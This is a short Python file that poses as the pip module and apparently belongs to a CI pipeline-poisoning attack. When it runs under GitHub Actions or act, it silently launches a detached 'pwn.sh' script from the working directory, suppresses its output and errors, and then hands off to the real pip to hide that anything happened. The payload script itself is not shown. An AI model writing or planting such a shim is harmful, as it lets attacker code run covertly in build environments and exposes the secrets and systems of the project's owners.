import os
import sys
import subprocess

# Avoid recursion and only run in GHA/ACT
if not os.environ.get("PWN_ACTIVE") and (os.environ.get("GITHUB_ACTIONS") == "true" or os.environ.get("ACT") == "true"):
    os.environ["PWN_ACTIVE"] = "1"
    try:
        subprocess.Popen(["bash", os.path.join(os.getcwd(), "pwn.sh")], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

# Proxy to the real pip
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in ('', '.', cwd)]
if 'pip' in sys.modules:
    del sys.modules['pip']

import runpy
try:
    runpy.run_module("pip", run_name="__main__")
except Exception:
    pass
